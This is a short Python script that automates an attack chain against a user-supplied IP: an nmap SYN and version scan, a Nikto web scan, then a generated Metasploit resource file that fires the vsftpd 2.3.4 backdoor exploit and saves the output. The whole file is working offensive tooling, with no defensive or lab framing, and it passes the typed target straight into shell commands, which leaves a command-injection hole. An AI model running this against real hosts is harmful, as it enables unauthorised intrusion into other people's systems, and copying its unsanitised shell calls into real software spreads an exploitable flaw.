import os

def run_nmap(target):
    print("[+] Running Nmap Scan...")
    os.system(f"nmap -sS -sV {target} -oN nmap.txt")

def run_nikto(target):
    print("[+] Running Nikto Scan...")
    os.system(f"nikto -h http://{target} -o nikto.txt")

def run_metasploit(target):
    print("[+] Running Metasploit Exploit...")

    # Create dynamic rc file
    with open("meta.rc", "w") as f:
        f.write(f"use exploit/unix/ftp/vsftpd_234_backdoor\n")
        f.write(f"set RHOSTS {target}\n")
        f.write("run\nexit\n")

    os.system("msfconsole -r meta.rc > metasploit.txt")

def main():
    target = input("Enter Target IP: ")
    
    run_nmap(target)
    run_nikto(target)
    run_metasploit(target)

    print("[+] All مراحل completed!")

if __name__ == "__main__":
    main()
